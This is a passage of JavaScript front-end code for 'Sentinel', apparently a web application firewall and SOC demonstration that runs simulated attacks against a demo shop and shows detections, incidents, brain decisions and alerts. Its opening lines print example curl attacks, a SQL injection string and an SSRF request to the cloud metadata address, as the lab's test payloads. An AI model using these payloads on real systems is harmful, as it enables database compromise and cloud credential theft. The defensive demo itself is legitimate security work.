        <pre class="mono" style="margin:0;white-space:pre-wrap;color:#b6c3d3">curl -i "${location.origin}/shop/api/products?id=1%27%20OR%20%271%27=%271"
curl -i "${location.origin}/shop/api/stock?url=http://169.254.169.254/latest/meta-data/"
curl -i "${location.origin}/shop/api/products?id=3"      # normal request, allowed</pre>
        <p class="muted" style="font-size:12.5px">NovaGear is a separate Cloudflare Worker with <b>no public address</b>. Sentinel reaches it over a private service binding, the way a WAF sits in front of an origin. <a href="/shop/" target="_blank" rel="noopener">Browse it through Sentinel ↗</a></p></div></div>
    </div>
    <div class="grid" style="align-content:start">
      <div class="phone"><div class="scr">
        <div class="bar"><span>SOC head · on call</span><span id="clock"></span></div>
        <div class="ttl"><div class="av">S</div><div><b style="font-size:13px">Sentinel Alerts</b><div class="faint" style="font-size:11px">bot · P1–P3 escalations</div></div></div>
        <div class="msgs" id="msgs"></div>
      </div></div>
      <div class="credit" style="text-align:center">Alerts appear here as soon as the brain decides. If a Telegram bot token is configured, P1 and P2 alerts also go to Telegram.</div>
    </div>
  </div>`;

  const paintSel = () => {
    for (const c of v.querySelectorAll('.lab-item')) { c.classList.toggle('on', LAB.sel.includes(c.dataset.id)); }
    for (const b of v.querySelectorAll('[data-add]')) { const on = LAB.sel.includes(b.dataset.add) && LAB.sel.length > 1; b.textContent = on ? '✓' : '+'; b.classList.toggle('on', on); }
    for (const b of v.querySelectorAll('[data-m]')) b.classList.toggle('on', b.dataset.m === LAB.mode);
    $('#mode').dataset.mode = LAB.mode;
    $('#lab-brief').innerHTML = briefHTML();
    LAB.pin = null;
    soon();
  };
  const setSel = ids => { LAB.sel = ids; saveSel(ids); paintSel(); };
  v.addEventListener('click', e => {
    const add = e.target.closest('[data-add]');
    if (add) { e.stopPropagation(); const id = add.dataset.add; setSel(LAB.sel.includes(id) ? (LAB.sel.length > 1 ? LAB.sel.filter(x => x !== id) : LAB.sel) : [...LAB.sel, id]); return; }
    const it = e.target.closest('.lab-item');
    if (it) { setSel([it.dataset.id]); return; }
    const only = e.target.closest('[data-only]');
    if (only) { setSel([only.dataset.only]); return; }
    const p = e.target.closest('[data-preset]');
    if (p) { setSel(PRESETS.find(x => x.id === p.dataset.preset).attacks.slice()); return; }
    const m = e.target.closest('[data-m]');
    if (m && !isLive()) { LAB.mode = m.dataset.m; paintSel(); return; }
    const tab = e.target.closest('[data-tab]');
    if (tab) { for (const b of v.querySelectorAll('[data-tab]')) b.classList.toggle('on', b === tab); for (const p2 of v.querySelectorAll('[data-pane]')) p2.hidden = p2.dataset.pane !== tab.dataset.tab; return; }
    const tr = e.target.closest('[data-tr]');
    if (tr) {
      const evs = scopeEvents(labScope().ids);
      const i = LAB.pin ? evs.findIndex(x => x.seq === LAB.pin) : evs.length - 1;
      if (tr.dataset.tr === 'live') LAB.pin = null;
      else { const j = Math.max(0, Math.min(evs.length - 1, i + (tr.dataset.tr === 'prev' ? -1 : 1))); LAB.pin = j === evs.length - 1 ? null : evs[j] && evs[j].seq; }
      lastTrace = ''; soon(); return;
    }
    const c = e.target.closest('[data-tw],[data-to]');
    if (c) { if (c.dataset.tw) LAB.term.who = c.dataset.tw; if (c.dataset.to) LAB.term.out = c.dataset.to; soon(); }
  });
  v.addEventListener('keydown', e => { const it = e.target.closest('.lab-item'); if (it && (e.key === 'Enter' || e.key === ' ')) { e.preventDefault(); setSel([it.dataset.id]); } });
  $('#lab-q').oninput = e => {
    const q = e.target.value.trim().toLowerCase();
    for (const it of v.querySelectorAll('.lab-item')) it.hidden = q && !it.dataset.q.includes(q);
    for (const g of v.querySelectorAll('.lab-g')) g.hidden = ![...g.querySelectorAll('.lab-item')].some(x => !x.hidden);
  };
  $('#launch').onclick = launch;
  $('#notif').onclick = async () => { if ('Notification' in window) { const p = await Notification.requestPermission(); $('#notif').textContent = p === 'granted' ? 'Desktop alerts on' : 'Desktop alerts blocked'; } beep('P2'); };
  if ('Notification' in window && Notification.permission === 'granted') $('#notif').textContent = 'Desktop alerts on';
  $('#term-dec').onchange = e => { LAB.term.decoded = e.target.checked; soon(); };
  $('#term-follow').onchange = e => { LAB.term.follow = e.target.checked; if (e.target.checked) $('#term').scrollTop = 1e9; soon(); };
  paintSel();
  let lastAlerts = -1, lastEv = '', lastTrace = '', lastHist = '';
  return {
    update() {
      const m = metrics();
      const running = isLive();
      $('#kpis').innerHTML = kpis(m);
      $('#lab-verdict').innerHTML = verdictHTML();
      $('#lab-verdict').className = 'lab-status panel' + (running ? ' running' : '');
      $('#lab-pipe').innerHTML = pipelineHTML();
      const tk = S.events.length + '|' + S.actions.length + '|' + LAB.pin + '|' + LAB.sel.join();
      if (tk !== lastTrace) { lastTrace = tk; $('#lab-trace').innerHTML = traceHTML(); }
      const hk = JSON.stringify(LAB.hist) + LAB.sel.join();
      if (hk !== lastHist) { lastHist = hk; $('#lab-cmp').innerHTML = compareHTML(); for (const el of v.querySelectorAll('[data-hist]')) el.innerHTML = histBadges(el.dataset.hist); }
      const ids = [...new Set([...(S.run && S.run.attacks || []), ...Object.keys(m.stages).filter(k => k !== 'users')]), 'users'];
      $('#results').innerHTML = ids.filter(id => m.stages[id]).map(id => {
        const g = m.stages[id];
        const firstStop = S.events.find(e => stageOf(e) === id && e.verdict !== 'allowed');
        const act = actionsFor(S.events.filter(e => stageOf(e) === id))[0];
        return `<tr><td><b>${esc(attackName(id))}</b></td><td class="n">${g.sent}</td><td class="n">${g.blocked}</td><td class="n">${g.dropped}</td><td class="n">${g.challenged}</td><td class="n">${g.allowed}</td><td class="n" style="${g.compromised ? 'color:#fb7185;font-weight:700' : ''}">${g.compromised}</td>
          <td class="muted" style="font-size:12px">${firstStop ? `${rel(firstStop.ts)} ${firstStop.verdict}${(firstStop.rules || []).length ? ' by rule ' + firstStop.rules[0] : ''}` : '—'}${act ? `<br>brain: ${esc(act.kind)} @ ${rel(act.ts)}` : ''}</td>
          <td>${id === 'users' ? (g.allowed === g.sent ? '<span class="pill ok">all allowed</span>' : `<span class="pill bad">${g.sent - g.allowed} blocked (false positives)</span>`) : attackStatus(g, running)}</td></tr>`;
      }).join('') || '<tr><td colspan="9" class="empty">Run an attack to see results.</td></tr>';
      $('#runinfo').innerHTML = S.run ? `run ${esc(S.run.id)} · ${S.run.mode === 'monitor' ? '<span class="pill bad">protection OFF</span>' : '<span class="pill ok">protection ON</span>'}` : '';
      const termKey = S.events.length + '|' + JSON.stringify(LAB.term);
      if (termKey !== lastEv) { lastEv = termKey; paintTerminal(); }
      $('#chart').innerHTML = trafficChart(S.events, S.actions);
      $('#chart-h').textContent = S.run ? `run started ${t(S.run.started)} UTC` : '';
      $('#acts').innerHTML = S.actions.filter(a => a.kind !== 'expired').slice().reverse().map(a => `<tr><td class="mono faint">${rel(a.ts)}</td><td><span class="pill ${a.tier.toLowerCase()}">${a.tier}</span></td><td><b>${esc(a.kind)}</b></td><td class="mono">${esc(a.target)}</td><td class="mono">${a.confidence ? a.confidence.toFixed(3) : '—'}</td><td class="muted">${esc(a.reason)}</td></tr>`).join('') || '<tr><td colspan="6" class="empty">No decisions yet.</td></tr>';
      if (S.alerts.length !== lastAlerts) {
        lastAlerts = S.alerts.length;
        const box = $('#msgs');
        box.innerHTML = S.alerts.map(al => `<div class="bubble"><b>${al.tier === 'P1' ? '🔴' : al.tier === 'P2' ? '🟠' : '🔵'} ${esc(al.title)}</b><pre>${esc(al.lines.join('\n'))}</pre>${al.needsApproval ? approveBtn(al.action, al.kind) : ''}<div class="t">${t(al.ts)} UTC</div></div>`).join('') || '<div class="empty">No alerts yet. They appear here as soon as the brain decides.</div>';
        box.scrollTop = box.scrollHeight;
      }
      $('#clock').textContent = new Date().toISOString().slice(11, 16) + ' UTC';
      for (const b of v.querySelectorAll('[data-m]')) b.disabled = running;
      const launchBtn = $('#launch');
      launchBtn.disabled = Boolean(S.runner) || !LAB.sel.length;
      launchBtn.classList.toggle('danger', LAB.mode === 'monitor');
      launchBtn.textContent = S.runner ? 'Attack running…' : !LAB.sel.length ? 'Choose an attack first' : `Run ${LAB.sel.length === 1 ? attackName(LAB.sel[0]) : LAB.sel.length + ' attacks'} · protection ${LAB.mode === 'monitor' ? 'OFF' : 'ON'}`;
      $('#launch-note').textContent = S.runner ? 'Watch the pipeline below. Protection is restored automatically when the run ends.'
        : `${PLAN_SIZE(LAB.sel)} attack requests plus real-shopper traffic. ${LAB.mode === 'monitor' ? 'The shop will be breached on purpose.' : 'Expect the engine and the brain to stop it.'}`;
    },
  };
}

// ---------- attacker terminal ----------
// Payloads arrive URL-encoded (%27%20OR...), which is correct but unreadable;
// the readable view decodes each query value once, exactly as the shop's
// parser would, and highlights it as the payload.
function readablePath(path, decoded) {
  const [p, q] = path.split(/\?(.*)/s);
  if (!q) return esc(decoded ? safeDecode(p) : p);
  if (!decoded) return `${esc(p)}?<span class="t-pay">${esc(q)}</span>`;
  const parts = q.split('&').map(kv => {
    const i = kv.indexOf('=');
    if (i < 0) return `<span class="t-pay">${esc(safeDecode(kv))}</span>`;
    return `${esc(safeDecode(kv.slice(0, i)))}=<span class="t-pay">${esc(safeDecode(kv.slice(i + 1)))}</span>`;
  });
  return `${esc(p)}?${parts.join('<span class="t-dim">&amp;</span>')}`;
}
function safeDecode(x) { try { return decodeURIComponent(x.replace(/\+/g, ' ')); } catch { return x; } }

function outcomeOf(e) {
  if (e.compromised) return ['breach', 'BREACHED', `the shop reports it worked: ${e.compromised}`];
  if (e.would_block) return ['would', 'GOT IN', `protection OFF; would have been blocked by rule ${(e.rules || [])[0] || '?'}`];
  if (e.verdict === 'blocked') return ['block', 'BLOCKED', `${(e.cats || []).join(', ') || 'signature'} · rule ${(e.rules || []).slice(0, 3).join(', ')}`];
  if (e.verdict === 'dropped') return ['drop', 'DROPPED', 'source already blocked by the brain'];
  if (e.verdict === 'challenged') return ['chal', 'CHALLENGED', 'the brain demands a browser check first'];
  return ['pass', String(e.status), e.role === 'user' ? 'normal shopper request' : 'reached the shop, no effect'];
}

function paintTerminal() {
  const T = LAB.term;
  const who = e => e.role === 'user' ? 'users' : stageOf(e);
  const pool = S.events;
  const counts = {};
  for (const e of pool) counts[who(e)] = (counts[who(e)] || 0) + 1;
  const attackIds = Object.keys(counts).filter(k => k !== 'users' && k !== 'external');
  const nAtt = pool.filter(e => e.role !== 'user').length;
  const chip = (attr, val, label, n, on) => `<button class="tchip ${on ? 'on' : ''}" ${attr}="${esc(val)}">${esc(label)}${n === undefined ? '' : ` <b>${n}</b>`}</button>`;
  $('#term-who').innerHTML = chip('data-tw', 'attacks', 'All attacks', nAtt, T.who === 'attacks')
    + attackIds.map(id => chip('data-tw', id, attackName(id), counts[id], T.who === id)).join('')
    + (counts.external ? chip('data-tw', 'external', 'You (curl)', counts.external, T.who === 'external') : '')
    + chip('data-tw', 'users', 'Real shoppers', counts.users || 0, T.who === 'users')
    + chip('data-tw', 'everything', 'Everything', pool.length, T.who === 'everything');
  const bySrc = pool.filter(e => T.who === 'everything' ? true : T.who === 'attacks' ? e.role !== 'user' : who(e) === T.who);
  const oc = k => bySrc.filter(e => outcomeOf(e)[0] === k).length;
  const stopped = bySrc.filter(e => ['block', 'drop', 'chal'].includes(outcomeOf(e)[0])).length;
  const through = bySrc.filter(e => ['pass', 'would', 'breach'].includes(outcomeOf(e)[0])).length;
  $('#term-out').innerHTML = chip('data-to', 'all', 'All', bySrc.length, T.out === 'all') + chip('data-to', 'stopped', 'Stopped', stopped, T.out === 'stopped')
    + chip('data-to', 'through', 'Got through', through, T.out === 'through') + chip('data-to', 'breach', 'Breached', oc('breach'), T.out === 'breach');
  const shown = bySrc.filter(e => {
    const k = outcomeOf(e)[0];
    return T.out === 'all' || (T.out === 'stopped' && ['block', 'drop', 'chal'].includes(k)) || (T.out === 'through' && ['pass', 'would', 'breach'].includes(k)) || (T.out === 'breach' && k === 'breach');
  });
  const tail = shown.slice(-300);
  $('#term-count').textContent = shown.length ? `showing ${tail.length < shown.length ? 'the last ' + tail.length + ' of ' : ''}${shown.length} request${shown.length === 1 ? '' : 's'}` : '';
  const term = $('#term');
  term.innerHTML = tail.map(e => {
    const [k, label, why] = outcomeOf(e);
    return `<div class="tl ${k}"><span class="t-time">${rel(e.ts)}</span><span class="t-badge ${k}">${esc(label)}</span><span class="t-who">${esc(attackName(who(e)))}</span><span class="t-src">${esc(e.src)}</span><span class="t-req"><b>${esc(e.method)}</b> ${readablePath(e.path, T.decoded)}</span><span class="t-why">${esc(why)}</span></div>`;
  }).join('') || `<div class="t-empty">$ ${pool.length ? 'nothing matches this filter yet' : 'waiting for attack traffic… launch an attack above'}</div>`;
  if (T.follow) term.scrollTop = term.scrollHeight;
}

function PLAN_SIZE(ids) { return ATTACKS.filter(a => ids.includes(a.id)).reduce((n, a) => n + a.gen().length, 0); }

async function launch() {
  if (!LAB.sel.length) return;
  if (LAB.mode === 'monitor' && !confirm('Protection OFF: attacks will reach the shop and succeed. Protection is restored automatically when the run ends. Continue?')) return;
  beep('P3');
  const r = await api('/api/run/start', { mode: LAB.mode, attacks: LAB.sel });
  const j = await r.json();
  if (!r.ok) { alert(j.message || j.error); return; }
  S.sent = {}; S.edge = {};
  S.runner = new AbortController();
  soon();
  try {
    await runPlan({ base: location.origin, token: j.token, plan: buildPlan(LAB.sel), signal: S.runner.signal, onResult: (item, status, verdict) => { S.sent[item.attack] = (S.sent[item.attack] || 0) + 1; if (status === 403 && !verdict) S.edge[item.attack] = (S.edge[item.attack] || 0) + 1; soon(); } });
  } finally {
    S.runner = null;
    const mode = LAB.mode, ids = LAB.sel.slice();
    setTimeout(() => { snapshotRun(mode, ids); soon(); }, 1500);
    api('/api/run/stop', {});
    soon();
  }
}

function viewIncidents(arg) {
  const v = $('#view');
  if (arg) return viewIncident(arg);
  v.innerHTML = `<div class="panel"><header><h3>Incidents in this run</h3><div class="grow"></div><span class="hint">opened and closed by the brain; counts from the event log</span></header><div class="scroll"><table class="t"><thead><tr><th>ID</th><th>Title</th><th>Tier</th><th>Status</th><th>Confidence</th><th>Sources</th><th>Requests</th><th>Stopped</th><th>Reached app</th><th>Opened</th><th>Actions</th></tr></thead><tbody id="incs"></tbody></table></div></div>`;
  $('#incs').onclick = e => { const tr = e.target.closest('tr[data-id]'); if (tr) location.hash = '#/incidents/' + tr.dataset.id; };
  return {
    update() {
      $('#incs').innerHTML = (S.brain.incidents || []).slice().reverse().map(i => {
        const m = metrics(S.events.filter(e => i.sources.includes(e.src)));
        return `<tr data-id="${i.id}" style="cursor:pointer"><td class="mono"><a href="#/incidents/${i.id}">${i.id}</a></td><td><b>${esc(i.title)}</b></td><td><span class="pill ${(i.tier || 'P4').toLowerCase()}">${i.tier}</span></td><td><span class="pill ${i.status === 'open' ? 'bad' : 'ok'}">${i.status}</span></td><td class="mono">${i.confidence.toFixed(3)}</td><td class="n">${i.sources.length}</td><td class="n">${fmt(m.total)}</td><td class="n">${fmt(m.stopped)}</td><td class="n">${fmt(m.allowed)}</td><td class="mono faint">${t(i.opened)}</td><td class="n">${i.actions.length}</td></tr>`;
      }).join('') || '<tr><td colspan="11" class="empty">No incidents yet. Launch the attack on the live view.</td></tr>';
    },
  };
}

function viewIncident(id) {
  const v = $('#view');
  return {
    update() {
      const i = (S.brain.incidents || []).find(x => x.id === id);
      if (!i) { v.innerHTML = `<div class="empty">Incident ${esc(id)} is not in the current run.</div>`; return; }
      const evs = S.events.filter(e => i.sources.includes(e.src));
      const m = metrics(evs);
      const acts = S.actions.filter(a => a.incident === id);
      const cats = {};
      for (const e of evs) for (const c of e.cats || []) cats[c] = (cats[c] || 0) + 1;
      const rules = {};
      for (const e of evs) for (const r of e.rules || []) rules[r] = (rules[r] || 0) + 1;
      const paths = {};
      for (const e of evs) { const p = e.path.split('?')[0]; paths[p] = (paths[p] || 0) + 1; }
      const top = o => Object.entries(o).sort((a, b) => b[1] - a[1]).slice(0, 8);
      const first = evs[0], last = evs[evs.length - 1];
      v.innerHTML = `
      <div class="noprint" style="display:flex;gap:8px;margin-bottom:14px"><a class="btn small" href="#/incidents">← All incidents</a><div style="flex:1"></div><a class="btn small" href="/api/pcap?seqs=${evs.map(e => e.seq).join(',')}">Download incident pcapng</a><button class="btn small primary" onclick="print()">Save report as PDF</button></div>
      <div class="panel pad">
        <div style="display:flex;gap:10px;align-items:center"><span class="pill ${(i.tier || 'P4').toLowerCase()}">${i.tier}</span><span class="pill ${i.status === 'open' ? 'bad' : 'ok'}">${i.status}</span><span class="faint mono">${i.id} · run ${esc(S.run.id)}</span></div>
        <h2 style="margin:10px 0 6px">${esc(i.title)}</h2>
        <p class="muted" style="margin:0">Sentinel recorded ${fmt(m.total)} requests from ${i.sources.length} source address${i.sources.length > 1 ? 'es' : ''} between ${first ? t(first.ts) : '—'} and ${last ? t(last.ts) : '—'} UTC. ${fmt(m.stopped)} were stopped (${fmt(m.blocked)} blocked by signatures, ${fmt(m.dropped)} dropped and ${fmt(m.challenged)} challenged by brain decisions); ${fmt(m.allowed)} reached the application and ${fmt(m.compromised)} compromised it. The brain took ${acts.length} action${acts.length === 1 ? '' : 's'}; peak confidence ${i.confidence.toFixed(3)}.</p>
      </div>
      <div class="grid g6" style="margin-top:14px">${kpis(m)}</div>
      <div class="panel" style="margin-top:14px"><header><h3>Traffic from this actor</h3></header><div class="pad">${trafficChart(evs, acts)}${legend}</div></div>
      <div class="grid g2" style="margin-top:14px">
        <div class="panel"><header><h3>Decision timeline and the arithmetic behind it</h3></header><div class="pad">${acts.map(a => `<div style="padding:10px 0;border-bottom:1px solid var(--line)"><div style="display:flex;gap:8px;align-items:center"><span class="mono faint">${t(a.ts)}</span><span class="pill ${a.tier.toLowerCase()}">${a.tier}</span><b>${esc(a.kind)}</b><span class="mono">${esc(a.target)}</span><span class="grow"></span><span class="mono">${a.confidence ? 'confidence ' + a.confidence.toFixed(3) : ''}</span></div><div class="muted" style="margin:4px 0">${esc(a.reason)}</div>${(a.evidence || []).map(x => `<div class="mathline">• ${esc(x)}</div>`).join('')}</div>`).join('')}</div></div>
        <div class="grid" style="align-content:start">
          <div class="panel"><header><h3>Sources</h3></header><div class="pad mono" style="font-size:12px;line-height:1.8">${i.sources.map(esc).join(' · ')}<div class="faint" style="margin-top:6px">fingerprints: ${i.fps.map(esc).join(', ')}</div></div></div>
          <div class="panel"><header><h3>What was matched</h3></header><table class="t"><thead><tr><th>Category</th><th class="n">Requests</th></tr></thead><tbody>${top(cats).map(([k, n]) => `<tr><td>${esc(k)}</td><td class="n">${n}</td></tr>`).join('') || '<tr><td colspan="2" class="faint">No signature matches (behavioural detection)</td></tr>'}</tbody></table></div>
          <div class="panel"><header><h3>Top rules</h3></header><table class="t"><thead><tr><th>Rule</th><th class="n">Hits</th></tr></thead><tbody>${top(rules).map(([k, n]) => `<tr><td class="mono">${k}</td><td class="n">${n}</td></tr>`).join('') || '<tr><td colspan="2" class="faint">—</td></tr>'}</tbody></table></div>
          <div class="panel"><header><h3>Targeted paths</h3></header><table class="t"><thead><tr><th>Path</th><th class="n">Requests</th></tr></thead><tbody>${top(paths).map(([k, n]) => `<tr><td class="mono trunc">${esc(k)}</td><td class="n">${n}</td></tr>`).join('')}</tbody></table></div>
        </div>
      </div>
      <div class="panel" style="margin-top:14px"><header><h3>Alerts sent to the SOC head</h3></header><div class="alerts" style="max-height:none">${S.alerts.filter(a => a.incident === id).map(a => alertHTML(a, false)).join('') || '<div class="empty">None</div>'}</div></div>
      <p class="faint" style="font-size:11.5px">Generated by Sentinel from the event log of run ${esc(S.run.id)}. Source addresses in the simulated attack are from RFC 5737 documentation ranges.</p>`;
    },
  };
}

function viewBrain() {
  const v = $('#view');
  v.innerHTML = `
  <div class="grid g2">
    <div class="panel"><header><h3>How the brain decides</h3></header><div class="pad">
      <p style="margin-top:0">Each piece of evidence has a weight p. Confidence is a noisy-OR, so independent signals add up and no single weak signal can trigger an action:</p>
      <div class="mathline" style="font-size:14px;padding:8px 12px;background:#070c14;border-radius:8px;border:1px solid var(--line2)">confidence = 1 − Π (1 − pᵢ)   over the last ${S.policy ? S.policy.window_s : 60} s</div>
      <table class="t" style="margin-top:12px"><thead><tr><th>Evidence</th><th class="n">p</th></tr></thead><tbody id="w"></tbody></table>
    </div></div>
    <div class="grid" style="align-content:start">
      <div class="panel"><header><h3>Action thresholds and guardrails</h3></header><table class="t"><tbody id="th"></tbody></table><div class="pad muted" style="font-size:12.5px">Never acts on the allowlist · nothing wider than one address without a human · every action expires after ${S.policy ? S.policy.block_ttl_min : 60} min · incidents close only after ${S.policy ? S.policy.quiet_close_s : 45} s with no hostile request · monitor-only switch for the admin.</div></div>
      <div class="panel"><header><h3>Waiting for a human</h3></header><div class="pad" id="pending"></div></div>
      <div class="panel"><header><h3>Active enforcement</h3></header><table class="t"><thead><tr><th>Type</th><th>Target</th><th>Expires</th><th></th></tr></thead><tbody id="enf"></tbody></table></div>
    </div>
  </div>
  <div class="grid g2" style="margin-top:16px">
    <div class="panel"><header><h3>Virtual patches</h3><div class="grow"></div><a class="hint" href="#/anatomy/sqli">see one being derived →</a></header><div class="pad" id="vps"></div></div>
    <div class="panel"><header><h3>Learned positive model</h3><div class="grow"></div><span class="hint" id="pm-h"></span></header><div class="scroll" style="max-height:300px"><table class="t"><thead><tr><th>Endpoint · parameter</th><th class="n">Samples</th><th>Class</th><th>Examples</th></tr></thead><tbody id="pm"></tbody></table></div></div>
  </div>
  <div class="panel" style="margin-top:16px"><header><h3>Decision log</h3><div class="grow"></div><span class="hint">every action with the evidence that produced it</span></header><div class="scroll" style="max-height:520px"><table class="t"><thead><tr><th>#</th><th>Time</th><th>Tier</th><th>Decision</th><th>Target</th><th>Incident</th><th>Confidence</th><th>Evidence</th></tr></thead><tbody id="log"></tbody></table></div></div>`;
  v.addEventListener('click', async e => {
    const b = e.target.closest('[data-unblock]');
    if (!b) return;
    const r = await api('/api/unblock', { target: b.dataset.unblock });
    if (!r.ok) alert((await r.json()).error);
  });
  return {
    update() {
      if (S.policy) {
        $('#w').innerHTML = S.policy.weights.map(([k, p]) => `<tr><td>${esc(k)}</td><td class="n mono">${p.toFixed(2)}</td></tr>`).join('');
        $('#th').innerHTML = S.policy.thresholds.map(([k, p]) => `<tr><td>${esc(k)}</td><td class="n mono">${p.toFixed(2)}</td></tr>`).join('');
      }
      const pend = S.alerts.filter(a => a.needsApproval);
      $('#pending').innerHTML = pend.map(a => alertHTML(a, true)).join('') || '<span class="faint">Nothing pending.</span>';
      const rows = [];
      for (const [k, exp] of Object.entries(S.brain.blocked_ip || {})) rows.push(['IP block', k, exp]);
      for (const [k, exp] of Object.entries(S.brain.blocked_net || {})) rows.push(['Network block', k, exp]);
      for (const [k, exp] of Object.entries(S.brain.challenged || {})) rows.push(['Challenge (fingerprint)', k, exp]);
      for (const k of S.brain.watch || []) rows.push(['Watchlist', k, 0]);
      for (const [k, exp] of Object.entries(S.brain.rate_limited || {})) rows.push(['Rate limit', k, exp]);
      for (const [k, exp] of Object.entries(S.brain.protected || {})) rows.push(['Protected account', 'account:' + k, exp]);
      const vps = S.brain.patches || [];
      $('#vps').innerHTML = vps.length ? vps.map(p => `<div class="an-patch ${p.active ? 'on' : ''}"><div class="hd"><b class="mono">${esc(p.id)}</b><span class="pill ${p.active ? 'ok' : 'warn'}">${p.active ? 'active' : 'awaiting approval'}</span><span class="grow"></span><span class="faint mono">refused ${p.refused}</span></div><div class="mono" style="margin:6px 0">${esc(p.rule)}</div><div class="faint" style="font-size:12px">learned from ${p.learned_from} benign requests · trigger: ${esc(p.trigger)}</div></div>`).join('')
        : '<div class="faint" style="font-size:12.5px">None in this run. When a parameter is attacked, the brain derives a positive-security rule from what benign traffic sent there. It applies the rule to every source when all learned values fit (at least 12 of them), and otherwise asks a human.</div>';
      const cls = c => { for (const k of ['integer', 'slug', 'email', 'relative-path']) if (c.counts && c.counts[k] === c.n) return k; return ''; };
      $('#pm-h').textContent = `baseline ${S.brain.baseline || 0} benign requests + live traffic · ${S.brain.owned || 0} sessions with learned orders`;
      $('#pm').innerHTML = (S.brain.profiles || []).map(p => `<tr><td class="mono">${esc(p.key)}</td><td class="n">${p.n}</td><td>${cls(p) ? `<span class="pill info">${cls(p)}</span>` : '<span class="faint">free text (not patchable)</span>'}</td><td class="mono faint trunc" style="max-width:220px">${esc(p.sample.join(' · '))}</td></tr>`).join('') || '<tr><td colspan="4" class="empty">Nothing learned yet.</td></tr>';
      const canWrite = S.me && S.me.role !== 'demo';
      $('#enf').innerHTML = rows.map(([a, b, c]) => `<tr><td>${a}</td><td class="mono">${esc(b)}</td><td class="mono faint">${c ? t(c) + ' UTC' : '—'}</td><td>${c && canWrite ? `<button class="btn small" data-unblock="${esc(b)}">Roll back</button>` : ''}</td></tr>`).join('') || '<tr><td colspan="4" class="empty">Nothing enforced.</td></tr>';
      $('#log').innerHTML = S.actions.slice().reverse().map(a => `<tr><td class="mono faint">${a.id}</td><td class="mono">${t(a.ts)}</td><td><span class="pill ${a.tier.toLowerCase()}">${a.tier}</span></td><td><b>${esc(a.kind)}</b>${a.needs_approval ? ' <span class="pill warn">needs approval</span>' : ''}</td><td class="mono">${esc(a.target)}</td><td class="mono">${a.incident ? `<a href="#/incidents/${a.incident}">${a.incident}</a>` : ''}</td><td class="mono">${a.confidence ? a.confidence.toFixed(3) : ''}</td><td class="muted" style="font-size:12px">${esc(a.reason)}${(a.evidence || []).map(x => '<br>• ' + esc(x)).join('')}</td></tr>`).join('') || '<tr><td colspan="8" class="empty">No decisions yet.</td></tr>';
    },
  };
}

function viewAlerts() {
  const v = $('#view');
  v.innerHTML = `
  <div class="grid g31">
    <div class="panel"><header><h3>Alert feed</h3><div class="grow"></div><span class="hint">one alert per decision, grouped by incident</span></header><div class="alerts" id="al" style="max-height:none"></div></div>
    <div class="grid" style="align-content:start">
      <div class="panel"><header><h3>Delivery channels</h3></header><div class="pad kv2">
        <div>Console</div><div><span class="pill ok">live</span> WebSocket push to every open console</div>
        <div>Desktop</div><div id="dn"></div>
        <div>Sound</div><div>P1 and P2 play a tone</div>
        <div>Telegram</div><div>P1 and P2, when the admin sets a bot token</div>
        <div>Webhook</div><div>Same JSON to Slack, Teams or a SIEM (self-hosted sensor)</div>
      </div></div>
      <div class="panel"><header><h3>Tiers</h3></header><table class="t"><tbody>
        <tr><td><span class="pill p1">P1</span></td><td>Source blocked at confidence ≥ 0.90, or a request compromised the app</td></tr>
        <tr><td><span class="pill p2">P2</span></td><td>Challenge, network block recommendation or approval</td></tr>
        <tr><td><span class="pill p3">P3</span></td><td>Watchlist (recon), incident contained</td></tr>
        <tr><td><span class="pill p4">P4</span></td><td>Expiries and rollbacks (audit log)</td></tr>
      </tbody></table></div>
    </div>
  </div>`;
  const dn = () => { $('#dn').innerHTML = !('Notification' in window) ? 'Not supported here' : Notification.permission === 'granted' ? '<span class="pill ok">on</span>' : `<button class="btn small" id="en">Enable</button>`; const en = $('#en'); if (en) en.onclick = async () => { await Notification.requestPermission(); dn(); }; };
  dn();
  return { update() { $('#al').innerHTML = S.alerts.slice().reverse().map(a => alertHTML(a, true)).join('') || '<div class="empty">No alerts in this run yet.</div>'; } };
}

// ----- protocol analyser -----
const FIELDS = {
  'ip.src': e => e.src, 'ip.addr': e => e.src, 'ip.dst': e => (e.src.includes(':') ? SERVER_V6 : SERVER_V4),
  'http.request.method': e => e.method, 'http.request.uri': e => e.path, 'http.user_agent': e => e.ua, 'http.response.code': e => e.status,
  'sentinel.verdict': e => e.verdict, 'sentinel.score': e => e.score, 'sentinel.rule': e => (e.rules || []).join(','), 'sentinel.category': e => (e.cats || []).join(','),
  'sentinel.actor': e => stageOf(e), 'frame.len': e => e.len || 0,
};
function compileFilter(src) {
  src = src.trim();
  if (!src) return () => true;
  const ors = src.split(/\s*(?:\|\||\bor\b)\s*/);
  const groups = ors.map(o => o.split(/\s*(?:&&|\band\b)\s*/).map(term => {
    let neg = false;
    term = term.trim();
    if (term.startsWith('!')) { neg = true; term = term.slice(1).trim(); }
    if (term === 'http' || term === 'tcp' || term === 'ip') return () => !neg;
    const m = term.match(/^([a-z_.]+)\s*(==|!=|>=|<=|>|<|contains|matches|~)\s*(.+)$/);
    if (!m || !FIELDS[m[1]]) throw new Error('unknown term: ' + term);
    const [, f, op, rawv] = m;
    const val = rawv.replace(/^"(.*)"$/, '$1');
    const get = FIELDS[f];
    let fn;
    if (op === '==') fn = e => String(get(e)).split(',').includes(val) || String(get(e)) === val;
    else if (op === '!=') fn = e => String(get(e)) !== val;
    else if (op === 'contains') fn = e => String(get(e)).toLowerCase().includes(val.toLowerCase());
    else if (op === 'matches' || op === '~') { const re = new RegExp(val, 'i'); fn = e => re.test(String(get(e))); }
    else { const n = Number(val); fn = { '>': e => get(e) > n, '<': e => get(e) < n, '>=': e => get(e) >= n, '<=': e => get(e) <= n }[op]; }
    return neg ? e => !fn(e) : fn;
  }));
  return e => groups.some(g => g.every(f => f(e)));
}
const hexdump = bytes => {
  let out = '';
  for (let i = 0; i < bytes.length; i += 16) {
    const row = [...bytes.slice(i, i + 16)];
    out += `<span class="o">${i.toString(16).padStart(4, '0')}</span>  ${row.map(b => b.toString(16).padStart(2, '0')).join(' ').padEnd(48)}  ${esc(row.map(b => b >= 32 && b < 127 ? String.fromCharCode(b) : '.').join(''))}\n`;
  }
  return out;
};

function viewAnalyser(arg) {
  const v = $('#view');
  v.innerHTML = `
